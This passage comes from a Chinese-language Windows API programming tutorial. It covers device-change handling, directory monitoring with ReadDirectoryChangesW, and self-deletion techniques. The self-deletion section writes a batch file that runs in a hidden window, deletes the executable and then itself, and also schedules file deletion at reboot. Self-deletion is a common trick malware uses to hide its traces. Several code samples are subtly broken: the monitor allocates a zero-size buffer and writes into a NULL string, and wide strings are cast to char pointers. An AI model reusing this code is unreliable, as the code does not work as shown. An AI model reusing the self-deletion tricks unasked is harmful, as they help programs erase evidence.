        //跟上面一样
        break;
    default:
        break;
    };
    return 0;
};
BOOL CALLBACK ProgMainDlg(HWND hWnd, UINT uiMsg, WPARAM wParam, LPARAM lParam) {
    if (WM_DEVICECHANGE == uiMsg)
        OnDeviceChange(wParam, lParam);
    else if (WM_CLOSE == uiMsg)
        ::EndDialog(hWnd, NULL);
    return FALSE;
};
int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevinstance, LPSTR lpCmdLine, int nCmdShow) {
    ::DialogBoxParam(hInstance, (LPCSTR)IDD_DIALOG1, NULL, (DLGPROC)ProgMainDlg, NULL);
    ::ExitProcess(NULL);
    return 0;
};
```

## 文件监控

### ReadDirectoryChangesW

监控文件目录。

```c++
BOOL WINAPI ReadDirectoryChagnesW(
    _In_ HANDLE hDirectory,
    //要监视的目录句柄
    _Out_ LPVOID lpBuffer,
    _In_ DWORD nBufferLength,
    _In_ BOOL bWatchSubtree,
    //TRUE监视整个该目录的目录树 FALSE仅当前目录
    _In_ DWORD dwNotifyFilter,
    _Out_ptr_ LPDWORD lpBytesReturned,
    _Inout_opt_ LPOVERLAPPED lpOverlapped,
    _In_opt_ LPOVERLAPPED_COMPLETION_ROUTINE lpCompletionRoutine
)//同步成功/异步排队成功非0 失败0
```

### 例子

监控C盘文件更改。

```c++
DWORD CALLBACK MonitorFileThreadProc(LPVOID lpVoid) {
    LPCWSTR pszDirectory = (LPCWSTR)lpVoid;
    DWORD dwBufferSize = 0;
    BOOL bRet = FALSE;
    DWORD dwRet = 0;
    PCHAR szTemp = NULL;
    HANDLE hDirectory = ::CreateFile(pszDirectory, FILE_LIST_DIRECTORY, FILE_SHARE_READ | FILE_SHARE_WRITE, NULL, OPEN_EXISTING, FILE_FLAG_BACKUP_SEMANTICS, NULL);
    if (INVALID_HANDLE_VALUE == hDirectory)
        return 1;
    PBYTE pBuf = new BYTE[dwBufferSize];
    if (NULL == pBuf)
        return 2;
    FILE_NOTIFY_INFORMATION* pFileNotifyInfo = (FILE_NOTIFY_INFORMATION*)pBuf;
    do {
        ::RtlZeroMemory(pFileNotifyInfo, dwBufferSize);
        bRet = ::ReadDirectoryChangesW(hDirectory, pFileNotifyInfo, dwBufferSize, TRUE, FILE_NOTIFY_CHANGE_FILE_NAME | FILE_NOTIFY_CHANGE_ATTRIBUTES | FILE_NOTIFY_CHANGE_LAST_WRITE, &dwRet, NULL, NULL);
        if (FALSE == bRet)
            break;
        ::WideCharToMultiByte(CP_ACP, 0, (wchar_t*)(&pFileNotifyInfo->FileName), (pFileNotifyInfo->FileNameLength/2), szTemp, MAX_PATH, NULL, NULL);
        switch (pFileNotifyInfo->Action) {
            case FILE_ACTION_ADDED: {
                printf("%s\n", szTemp);
                break;
            };
            case FILE_ACTION_REMOVED: {
                printf("%s\n", szTemp);
                break;
            };
            case FILE_ACTION_MODIFIED: {
                printf("%s\n", szTemp);
                break;
            };
            case FILE_ACTION_RENAMED_OLD_NAME: {
                printf("%s\n", szTemp);
                if (0 != pFileNotifyInfo->NextEntryOffset) {
                    FILE_NOTIFY_INFORMATION* tmpBuffer = (FILE_NOTIFY_INFORMATION*)((DWORD)pFileNotifyInfo + pFileNotifyInfo->NextEntryOffset);
                    switch (tmpBuffer->Action) {
                        case FILE_ACTION_RENAMED_NEW_NAME: {
                            ::RtlZeroMemory(szTemp, MAX_PATH);
                            WideCharToMultiByte(CP_ACP, 0, tmpBuffer->FileName, (tmpBuffer->FileNameLength / 2), szTemp, MAX_PATH, NULL, NULL);
                            printf("-> %s\n", szTemp);
                            break;
                        };
                        default:
                            break;
                    };
                };
                break;
            };
            case FILE_ACTION_RENAMED_NEW_NAME: {
                printf("%s\n", szTemp);
                break;
            };
        };
    } while (bRet);
    ::CloseHandle(hDirectory);
    return 0;
};
int main(int argc,char* argv[]) {
    char* pszDirectory = (char*)"C:\\";
    HANDLE hThread = ::CreateThread(NULL, 0, MonitorFileThreadProc, pszDirectory, 0, NULL);
    ::WaitForSingleObject(hThread, INFINITE);
    ::CloseHandle(hThread);
    return 0;
};
```

## 自删除

### MoveFileEx

移动现有文件或目录。

```c++
BOOL WINAPI MoveFileEx(
    _In_ LPCTSTR lpExistingFileName,
    //已存在的
    _In_ LPCTSTR lpNewFileName,
    //还未存在的
    _In_ DWORD dwFlags
    //选项 有枚举值
)//成功TRUE 失败FALSE
```

### 重启删除

在管理员或系统权限下使用`MOVEFILE_DELAY_UNTIL_REBOOT`时，该文件在启动AUTOCHK执行之后，页面文件创建之前，还未进入操作系统，所以想删啥删啥。该选项不能跟`MOVEFILE_COPY_ALLOWED`同时使用，这个选项在跨卷移动时用。删除路径前要加上前缀`\\?\`来表示为Unicode版本。

```c++
BOOL RebootDelete(PWCHAR pszFileName) {
    WCHAR szTemp[MAX_PATH] = L"\\\\?\\";
    ::lstrcat(szTemp, pszFileName);
    BOOL bRet = ::MoveFileEx(szTemp, NULL, MOVEFILE_DELAY_UNTIL_REBOOT);
    return bRet;
};
```

### 自删除

写批处理并运行，命令为`del %0`，延时$5$秒用`choice`的超时或`ping`来实现。

```c++
#include <tchar.h>
BOOL CreateChoiceBat(PWCHAR pszBatFileName) {
    INT iTime = 5;  // 等待多少秒后删除文件
    WCHAR szBat[MAX_PATH] = { 0 };
    ::wsprintf(szBat, L"@echo off\nchoice /t %d /d y /n >nul\ndel 33.exe\ndel %%0\n", iTime);
    FILE* fp = NULL;
    fopen_s(&fp, (PCHAR)pszBatFileName, "w+");
    if (NULL == fp)
        return FALSE;
    fwrite(szBat, (1 + ::lstrlen(szBat)), 1, fp);
    fclose(fp);
    return TRUE;
};
BOOL CreatePingBat(PWCHAR pszBatFileName) {
    INT iTime = 5; // 等待多少秒后删除文件
    WCHAR szBat[MAX_PATH] = { 0 };
    ::wsprintf(szBat, L"@echo off\nping 127.0.0.1 -n %d\ndel 33.exe\ndel %%0\n", iTime);
    FILE* fp = NULL;
    fopen_s(&fp, (PCHAR)pszBatFileName, "w+");
    if (NULL == fp)
        return FALSE;
    fwrite(szBat, (1 + ::lstrlen(szBat)), 1, fp);
    fclose(fp);
    return TRUE;
};
BOOL DelSelf(int iType) {
    BOOL bRet = FALSE;
    WCHAR szCurrentDirectory[MAX_PATH] = { 0 };
    WCHAR szBatFileName[MAX_PATH] = { 0 };
    WCHAR szCmd[MAX_PATH] = { 0 };
    ::GetModuleFileName(NULL, szCurrentDirectory, MAX_PATH);
    char* p = ::strrchr((PCHAR)szCurrentDirectory, '\\');
    p[0] = '\0';
    ::wsprintf(szBatFileName, L"%s\\temp.bat", szCurrentDirectory);
    ::wsprintf(szCmd, L"cmd /c call \"%s\"", szBatFileName);
    if (0 == iType)
        bRet = CreateChoiceBat(szBatFileName);
    else if (1 == iType)
        bRet = CreatePingBat(szBatFileName);
    if (bRet) {
        STARTUPINFO si = { 0 };
        PROCESS_INFORMATION pi;
        si.cb = sizeof(si);
        si.dwFlags = STARTF_USESHOWWINDOW;
        si.wShowWindow = FALSE;
        BOOL bRet = CreateProcess(NULL, szCmd, NULL, NULL, FALSE, CREATE_NEW_CONSOLE, NULL, NULL, &si, &pi);
        if (bRet) {
            CloseHandle(pi.hThread);
            CloseHandle(pi.hProcess);
            exit(0);
            ::ExitProcess(NULL);
        };
    };
    return bRet;
};
int _tmain(int argc, _TCHAR* argv[]){
    BOOL bRet = DelSelf(0);
    if (FALSE == bRet)
        printf("Selft Delete Error!\n");
    else
        printf("Selft Delete OK!\n");
    system("pause");
    return 0;
};
```
